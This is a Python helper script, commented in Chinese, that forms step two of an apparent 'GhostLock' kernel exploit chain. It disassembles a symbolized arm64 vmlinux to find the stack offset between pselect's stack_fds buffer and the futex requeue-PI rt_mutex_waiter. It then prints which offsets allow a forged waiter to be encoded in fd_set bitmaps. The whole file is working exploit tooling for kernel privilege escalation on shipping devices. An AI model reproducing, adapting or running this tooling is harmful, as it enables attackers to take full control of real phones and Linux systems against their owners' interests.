#!/usr/bin/env python3
"""02-pselect_shift.py — 计算 GhostLock 的 pselect 位移。

受害线程的 rt_mutex_waiter 落在 pselect 的 stack_fds 第几个 64 位字，
决定了伪造 waiter 的 10 个字怎么映射到 fd_set 位图上。

模型（和公开的 GhostLock 生成器一致）：
  两个系统调用跑在同一线程的同一块内核栈上，位置只差栈帧深度。
  pselect 链：sys_pselect6 -> core_sys_select，stack_fds 在 core_sys_select 帧内。
  futex   链：sys_futex -> do_futex -> [futex_wait_requeue_pi]
              waiter 在 futex_wait_requeue_pi 帧里；被内联时就在 do_futex 帧里。
              找法：rt_mutex_cleanup_proxy_lock(&q.pi_state->pi_mutex, &rt_waiter)
              调用点上的 x1。
  位移 = (waiter 地址 - stack_fds[0] 地址) / 8。

用法：
  python3 -I 02-pselect_shift.py <vmlinux> <llvm-objdump> <llvm-nm>

例：
  python3 -I 02-pselect_shift.py vmlinux \
      llvm-objdump llvm-nm

注意：
  - 需要带符号的 vmlinux（自编内核或从 boot.img 恢复的 kallsyms）。
  - ThinLTO / full LTO 会改变帧大小和函数内联，必须用和出货内核同版本的编译器。
  - 结果只是静态值；上机时还要用 kick oracle 确认。
"""
import bisect
import re
import subprocess
import sys

if len(sys.argv) != 4:
    sys.exit(__doc__)

vmlinux, objdump, nm = sys.argv[1:4]

out = subprocess.run([nm, "-S", "--defined-only", vmlinux],
                     capture_output=True, text=True, check=True).stdout
syms = {}
for line in out.splitlines():
    parts = line.split()
    if len(parts) == 4 and parts[2] in "tTwW":
        addr, size, _, name = parts
        syms.setdefault(name, [int(addr, 16), int(size, 16)])
starts = sorted(a for a, _ in syms.values())


def sym(name):
    if name not in syms:
        return None
    a, s = syms[name]
    if s == 0:
        i = bisect.bisect_right(starts, a)
        s = (starts[i] - a) if i < len(starts) else 0x1000
    return a, s


def dis(name, cap=0x4000):
    a, s = sym(name)
    if s > cap:
        s = cap
    r = subprocess.run(
        [objdump, "-d", "--no-show-raw-insn",
         f"--start-address={a:#x}", f"--stop-address={a + s:#x}", vmlinux],
        capture_output=True, text=True, check=True)
    return r.stdout


def first(names):
    for n in names:
        if n in syms:
            return n
    return None


def frame(text):
    """返回 (函数入口到栈顶的字节数, {x29: 相对入口 sp 的偏移, sp: 同上})。"""
    lines = []
    for l in text.splitlines():
        if ":" in l and l.split(":", 1)[0].strip().startswith("ffffff"):
            lines.append(l.split(":", 1)[1].strip())
    reg = {"x29": None, "sp": 0}
    p = m = None
    for l in lines[:12]:
        k = re.match(r"stp\s+x29,\s*x30,\s*\[sp,\s*#-(\d+)\]!", l)
        if k:
            p = int(k.group(1))
            reg["sp"] = -p
            continue
        k = re.match(r"sub\s+sp,\s*sp,\s*#(\d+)$", l)
        if k and m is None:
            m = int(k.group(1))
            reg["sp"] -= m
            continue
        k = re.match(r"mov\s+x29,\s*sp$", l)
        if k and reg["x29"] is None:
            reg["x29"] = reg["sp"]
            continue
        k = re.match(r"add\s+x29,\s*sp,\s*#(\d+)$", l)
        if k and reg["x29"] is None:
            reg["x29"] = reg["sp"] + int(k.group(1))
    return -reg["sp"], reg


def calls(text):
    return [re.search(r"<([^+>]+)", l).group(1)
            for l in text.splitlines() if re.search(r"\bbl\s+#", l)]


res = {}
pw = first(["sys_pselect6", "__arm64_sys_pselect6"])
fw = first(["sys_futex", "__arm64_sys_futex"])
need = [pw, "core_sys_select", fw, "do_futex"]
if any(n is None for n in need):
    sys.exit(f"缺符号: {need}")
D = {n: dis(n) for n in need}
assert "core_sys_select" in calls(D[pw]), f"{pw} 没有直接调 core_sys_select"
assert "do_futex" in calls(D[fw]), f"{fw} 没有直接调 do_futex"

fp, _ = frame(D[pw])
fc, _ = frame(D["core_sys_select"])
ff, _ = frame(D[fw])
fd, _ = frame(D["do_futex"])

# stack_fds：add xR, sp, #imm，且 xR 之后被按 fd_set 大小做偏移，
# 或者被存进栈上的 fds 结构（不同内核版本写法不同）。
add_sp = [(r, int(i)) for r, i in
          re.findall(r"\badd\s+(x\d+),\s*sp,\s*#(\d+)", D["core_sys_select"], re.I)]
body = D["core_sys_select"]
buf = sorted({i for r, i in add_sp if r != "x29" and (
    re.search(rf"\badd\s+x\d+,\s*{r},\s*x\d+,\s*lsl\s+#[45]\b", body, re.I)
    or re.search(rf"\b(?:stp|str)\s+{r},\s*x\d+,\s*\[sp,\s*#\d+\]", body, re.I)
    or re.search(rf"\bstp\s+x\d+,\s*{r},\s*\[sp,\s*#\d+\]", body, re.I))})
if len(buf) != 1:
    sys.exit(f"stack_fds 候选不唯一: {buf} / {add_sp}")
pbuf = buf[0]
pselect_word0 = -fp - fc + pbuf

# waiter：在 do_futex 或独立的 futex_wait_requeue_pi 里，
# 找 rt_mutex_cleanup_proxy_lock 调用点的 x1。
wf = first(["futex_wait_requeue_pi"])
if wf is None:
    wf = "do_futex"
if wf not in D:
    D[wf] = dis(wf)
fdw = 0 if wf == "do_futex" else frame(D[wf])[0]
lines = D[wf].splitlines()
idx = [i for i, l in enumerate(lines)
       if re.search(r"\bbl\s+#.*<rt_mutex_cleanup_proxy_lock>", l)]
if not idx:
    sys.exit(f"{wf} 里没有 rt_mutex_cleanup_proxy_lock 调用")
_, regs = frame(D[wf])
waiter = None
for i in idx:
    for l in reversed(lines[max(0, i - 40):i]):
        k = re.search(r"\b(sub|add)\s+x1,\s*(x29|sp),\s*#(\d+)", l)
        if k:
            base = regs[k.group(2)]
            waiter = base - int(k.group(3)) if k.group(1) == "sub" else base + int(k.group(3))
            break
    if waiter is not None:
        break
if waiter is None:
    sys.exit("没找到传给 rt_mutex_cleanup_proxy_lock 的 waiter 地址")
futex_waiter = -ff - (fdw if wf != "do_futex" else 0) + waiter
delta = futex_waiter - pselect_word0
shift, rem = divmod(delta, 8)
print(f"{pw} frame {fp:#x} | core_sys_select frame {fc:#x}, "
      f"stack_fds at sp+{pbuf:#x} => word0 at entry sp{pselect_word0:#x}")
print(f"{fw} frame {ff:#x} | do_futex frame {fd:#x} | waiter in {wf} "
      f"at entry sp{waiter:+#x} => waiter at entry sp{futex_waiter:#x}")
print(f"delta={delta:#x} ({delta} bytes)  shift={shift}  (rem {rem})")
print()
print("位移可行性（30 字 fd_set：in 0-4 / out 5-9 / ex 10-14 / "
      "res_in 15-19 / res_out 20-24 / res_ex 25-29）：")
print("  0-7   纯位图，直接编码")
print("  8-15  res-encode，需要多源编码器")
print("  16-17 勉强，prio/deadline 必须为 0")
print("  18+   不可行（lock 落入 res_ex，非 0 不可编码）")
